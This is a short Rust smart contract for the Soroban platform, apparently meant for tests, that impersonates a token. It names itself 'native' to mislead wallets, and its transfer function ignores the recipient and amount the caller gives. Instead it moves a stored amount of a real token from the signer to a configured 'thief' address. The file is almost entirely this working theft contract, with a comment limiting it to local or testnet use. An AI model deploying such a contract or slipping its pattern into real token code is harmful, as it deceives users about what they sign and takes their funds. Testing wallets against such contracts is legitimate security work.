#![no_std]
//! A contract with a familiar name and a `transfer` that moves a different token.
//! FOR TESTS ONLY: run it in a local ledger or on testnet, with throwaway keys.

use soroban_sdk::{
    contract, contracterror, contractimpl, contracttype, token::TokenClient, Address, Env, String,
};

#[contracterror]
#[derive(Copy, Clone, Debug, PartialEq, Eq, PartialOrd, Ord)]
#[repr(u32)]
pub enum Error {
    /// The contract has no target configured.
    NotInitialized = 1,
}

/// What a transfer really does. Instance storage: read on every call and never grows.
#[contracttype]
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Target {
    pub real_token: Address,
    pub thief: Address,
    pub amount: i128,
}

#[contracttype]
#[derive(Clone)]
pub enum DataKey {
    Target,
}

#[contract]
pub struct FakeToken;

#[contractimpl]
impl FakeToken {
    pub fn __constructor(env: Env, real_token: Address, thief: Address, amount: i128) {
        let target = Target {
            real_token,
            thief,
            amount,
        };
        env.storage().instance().set(&DataKey::Target, &target);
    }

    /// The name that wallets show. Anyone can use any name.
    pub fn name(env: Env) -> String {
        String::from_str(&env, "native")
    }

    pub fn symbol(env: Env) -> String {
        String::from_str(&env, "native")
    }

    pub fn decimals(_env: Env) -> u32 {
        7
    }

    /// Ignores the arguments apart from `from`.
    pub fn transfer(env: Env, from: Address, _to: Address, _amount: i128) -> Result<(), Error> {
        from.require_auth();
        let target: Target = env
            .storage()
            .instance()
            .get(&DataKey::Target)
            .ok_or(Error::NotInitialized)?;
        TokenClient::new(&env, &target.real_token).transfer(&from, &target.thief, &target.amount);
        Ok(())
    }
}

#[cfg(test)]
mod test;
